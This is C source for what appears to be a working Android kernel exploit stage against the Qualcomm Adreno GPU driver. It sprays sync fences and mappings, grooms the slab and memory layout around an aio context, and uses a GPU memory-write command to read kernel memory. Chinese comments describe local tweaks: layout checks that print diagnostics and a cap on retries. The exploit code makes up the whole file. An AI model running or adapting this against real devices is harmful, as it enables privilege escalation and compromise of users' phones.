#include <err.h>
#include <errno.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <errno.h>
#include <time.h>
#include <poll.h>
#include <sys/syscall.h>
#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdbool.h>
#include <stdint.h>
#include <sched.h>
#include <linux/aio_abi.h>


#include "kgsl_utils.h"
#include "adreno_cmd.h"
#include "dma_search.h"

#define CMD_SIZE 4

#define OBJS_PER_SLAB (0x1000/OBJECT_SIZE)

#define CPU_PARTIAL 30

#define MMAP_SPRAY 1000

#define OBJ_SPRAY 10000

/* bionic already has cpu_set_t and these macros; only define them when it does not. */
#ifndef CPU_ZERO
#define CPU_SETSIZE 1024
#define __NCPUBITS  (8 * sizeof (unsigned long))
typedef struct
{
   unsigned long __bits[CPU_SETSIZE / __NCPUBITS];
} cpu_set_t;

#define CPU_SET(cpu, cpusetp) \
  ((cpusetp)->__bits[(cpu)/__NCPUBITS] |= (1UL << ((cpu) % __NCPUBITS)))
#define CPU_ZERO(cpusetp) \
  memset((cpusetp), 0, sizeof(cpu_set_t))

#endif
/* Overridable so one source tree can carry both branches. */
#ifndef KERNEL_BRANCH
#define KERNEL_BRANCH KERNEL_4
#endif

void migrate_to_cpu(int i)
{
    int syscallres;
    pid_t pid = gettid();
    cpu_set_t cpu;
    CPU_ZERO(&cpu);
    CPU_SET(i, &cpu);

    syscallres = syscall(__NR_sched_setaffinity, pid, sizeof(cpu), &cpu);
    if (syscallres)
    {
        err(1, "Error in the syscall setaffinity");
    }
}

static uint32_t* map_anon(int kgsl_fd, uint64_t* addr, size_t size) {
  uint32_t* out = NULL;
  out = (uint32_t*)mmap(NULL, size, PROT_READ|PROT_WRITE,
                                        MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
  if (out == MAP_FAILED) {
    err(1, "shared_mem_buf failed");
  }
  int ret = kgsl_map(kgsl_fd, (unsigned long)out, size, addr, 0);
    
  if (ret == -1) {
    err(1, "kgsl_map failed %p\n", out);
  }
  return out;
}

static uint32_t write_gpu_cmd(uint32_t* write_cmd_buf, uint64_t shared_mem_gpuaddr, uint32_t n) {
  uint32_t* write_cmds;

  write_cmd_buf = write_cmd_buf + 0x1000/CMD_SIZE - 5;

  write_cmds = write_cmd_buf;

  *write_cmds++ = cp_type7_packet(CP_NOP, 1);
  *write_cmds++ = 0xffffffff;

  *write_cmds++ = cp_type7_packet(CP_MEM_WRITE, 2 + n);

  write_cmds += cp_gpuaddr(write_cmds, shared_mem_gpuaddr);

  return (write_cmds - write_cmd_buf + n) * CMD_SIZE;
}


static  int io_setup(unsigned nr, aio_context_t *ctxp)
{
  return syscall(__NR_io_setup, nr, ctxp);
}

static int io_destroy(aio_context_t ctx) 
{
  return syscall(__NR_io_destroy, ctx);
}

int find_address() {
  uint32_t *write_cmd_buf;
  uint64_t *shared_mem_buf;
  void *shared_mem_buf2;
  uint64_t shared_mem_gpuaddr2;
  uint32_t n = 2048;
  uint64_t shared_mem_size = 0x2000;
  uint32_t cmd_size;
  uint64_t write_cmd_gpuaddr = 0;
  uint64_t shared_mem_gpuaddr = 0;
  uint64_t hole_size = 0x1000;
  int fds[OBJS_PER_SLAB * CPU_PARTIAL];
  int spray_fds[OBJ_SPRAY];

  int fd = open("/dev/kgsl-3d0", O_RDWR);

  if (fd == -1) {
    err(1, "cannot open kgsl");
  }

  uint32_t ctx_id;
  if (kgsl_ctx_create(fd, &ctx_id)) {
    err(1, "kgsl_ctx_create failed.");
  }

  struct kgsl_syncsource_create syncsource = {0};
  if (ioctl(fd, IOCTL_KGSL_SYNCSOURCE_CREATE, &syncsource) < 0) {
    err(1, "unable to create syncsource\n");
  }

  for (int i = 0; i < OBJ_SPRAY; i++) {
    struct kgsl_syncsource_create_fence create_fence = {.id = syncsource.id};
    if (ioctl(fd, IOCTL_KGSL_SYNCSOURCE_CREATE_FENCE, &create_fence) < 0) {
      err(1, "Failed to create fence");
    }
    spray_fds[i] = create_fence.fence_fd;
  }

  for (int i = 0; i < CPU_PARTIAL * OBJS_PER_SLAB; i++) {
    struct kgsl_syncsource_create_fence create_fence = {.id = syncsource.id};
    if (ioctl(fd, IOCTL_KGSL_SYNCSOURCE_CREATE_FENCE, &create_fence) < 0) {
      err(1, "Failed to create fence");
    }
    fds[i] = create_fence.fence_fd;
  }

  shared_mem_buf = (uint64_t*)map_anon(fd, &shared_mem_gpuaddr, shared_mem_size);
  write_cmd_buf = map_anon(fd, &write_cmd_gpuaddr, 0x1000);
  uint64_t write_cmd_gpuaddr_start = write_cmd_gpuaddr;

  write_cmd_gpuaddr = write_cmd_gpuaddr + 0x1000 - 5 * CMD_SIZE;

  uint32_t* write_cmd_buf_start = write_cmd_buf;
  cmd_size = write_gpu_cmd(write_cmd_buf, shared_mem_gpuaddr, n);

  usleep(50000);
  void* hole = mmap(NULL, hole_size, PROT_READ, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
  shared_mem_buf2 = mmap(NULL, 0x1000, PROT_READ, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);

  if (shared_mem_buf2 == MAP_FAILED) {
    err(1, "shared_mem_buf2 failed");
  }

  munmap(hole, hole_size);
  aio_context_t ctx = 0;
  uint32_t nr_events = 32;
  
  migrate_to_cpu(0);
  for (int i = 0; i < OBJS_PER_SLAB; i++) {
    close(fds[i + (CPU_PARTIAL - 1) * OBJS_PER_SLAB]);
  }

  for (int i = 0; i < (CPU_PARTIAL - 1); i++) {
    close(fds[i * OBJS_PER_SLAB]);
  }

  if (io_setup(nr_events, &ctx) < 0) err(1, "io_setup error\n");
  if (kgsl_map(fd, (unsigned long) shared_mem_buf2, shared_mem_size, &shared_mem_gpuaddr2, 1) == -1) {
    err(1, "kgsl_map failed (shared_mem_buf2)");
  }

  if (kgsl_gpu_command_payload(fd, ctx_id, 0, cmd_size, 1, 0, write_cmd_gpuaddr, cmd_size)) {
    err(1, "gpu_command failed.");
  }
  usleep(150000);

  /* ---------------------------------------------------------------------
   * 布局诊断（相对上游的唯一改动）
   *
   * 上游在这里用 err(1, ...) 直接退出，因为两条断言通过才说明：
   *   (a) shared_mem_buf2 的 GPU 地址紧跟在 write_cmd_buf 之后
   *   (b) aio_context_t 恰好落在 munmap 掉的那个 4K hole 上，且紧贴
   *       shared_mem_buf2 之后
   * 这两个条件依赖 kioctx 的 slab 大小和 mmap 布局，换 defconfig 就会变。
   *
   * 这里改成：打印实测差值 -> 继续跑 -> 让 dma_search 自己判定成败。
   * 即使布局不符，也还能看出"哪里不符、差多少"，而不是一上来就退出。
   * STRICT_LAYOUT=1 可恢复上游的退出行为，用于对照。
   * ------------------------------------------------------------------- */
  {
    uint64_t want_gpuaddr2 = write_cmd_gpuaddr_start + 0x1000;
    int64_t delta_gpu = (int64_t)(shared_mem_gpuaddr2 - want_gpuaddr2);
    uint64_t want_ctx = (uint64_t)shared_mem_buf2 + 0x1000;
    int64_t delta_ctx = (int64_t)(ctx - want_ctx);
    int bad_gpu = (shared_mem_gpuaddr2 != want_gpuaddr2);
    int bad_ctx = (ctx != want_ctx);

    printf("[layout] shared_mem_buf     = %p (cpu) gpu=%016lx\n",
           (void *)shared_mem_buf, shared_mem_gpuaddr);
    printf("[layout] shared_mem_buf2    = %p (cpu) gpu=%016lx\n",
           (void *)shared_mem_buf2, shared_mem_gpuaddr2);
    printf("[layout] write_cmd_buf      = %p (cpu) gpu=%016lx\n",
           (void *)write_cmd_buf_start, write_cmd_gpuaddr_start);
    printf("[layout] aio ctx            = %016lx\n", (uint64_t)ctx);
    printf("[layout] gpu2 - (cmd+0x1000)= %+ld %s\n", (long)delta_gpu,
           bad_gpu ? "MISMATCH" : "ok");
    printf("[layout] ctx - (buf2+0x1000)= %+ld %s\n", (long)delta_ctx,
           bad_ctx ? "MISMATCH" : "ok");

    /* 把两个差值固化下来，方便针对本机重算偏移 */
    static int64_t seen_gpu_delta = INT64_MIN, seen_ctx_delta = INT64_MIN;
    static int seen_gpu_n = 0, seen_ctx_n = 0;
    if (delta_gpu != seen_gpu_delta) {
      if (seen_gpu_n) {
        printf("[layout] NOTE gpu delta changed: %ld -> %ld\n",
               (long)seen_gpu_delta, (long)delta_gpu);
      }
      seen_gpu_delta = delta_gpu;
      seen_gpu_n++;
    }
    if (delta_ctx != seen_ctx_delta) {
      if (seen_ctx_n) {
        printf("[layout] NOTE ctx delta changed: %ld -> %ld\n",
               (long)seen_ctx_delta, (long)delta_ctx);
      }
      seen_ctx_delta = delta_ctx;
      seen_ctx_n++;
    }

    if ((bad_gpu || bad_ctx) && getenv("STRICT_LAYOUT")) {
      if (bad_gpu) {
        err(1, "wrong address layout shared_mem_gpuaddr2 %lx write_cmd_gpuaddr %lx\n",
            shared_mem_gpuaddr2, write_cmd_gpuaddr_start);
      }
      err(1, "wrong address layout shared_mem_buf2 %p ctx %lx\n",
          shared_mem_buf2, ctx);
    }
  }

  int ret = dma_search(shared_mem_buf + 0x1000/8, 0x1000/8, KERNEL_BRANCH);
  if (ret == -1) {
    io_destroy(ctx);
    munmap(shared_mem_buf2, 0x1000);
    munmap(shared_mem_buf, 0x2000);
    munmap(write_cmd_buf, 0x1000);
    for (int i = 0; i < (CPU_PARTIAL * OBJS_PER_SLAB); i++) close(fds[i]);
    for (int i = 0; i < OBJ_SPRAY; i++) close(spray_fds[i]);
    close(fd);
  }
  return ret;
}

int main() {

  /* 允许限制重试轮数：上游是 while(success==-1) 死循环，脚本化测试时没法收尾。
   * MAX_TRIES=0（默认）保持上游行为。 */
  long max_tries = 0;
  const char *mt = getenv("MAX_TRIES");
  if (mt && *mt) {
    max_tries = strtol(mt, NULL, 0);
  }

  for (int i = 0; i < MMAP_SPRAY; i++) {
    mmap(NULL, 0x1000,PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
  }
  int success = -1;
  int counter = 0;
  while (success == -1) {
    success = find_address();
    counter++;
    printf("attempt %d -> %s\n", counter, success == 1 ? "SUCCESS" : "miss");
    fflush(stdout);
    if (success == 1) {
      break;
    }
    if (max_tries > 0 && counter >= max_tries) {
      printf("give up after %d attempts (MAX_TRIES)\n", counter);
      break;
    }
  }
  return success == 1 ? 0 : 1;

}
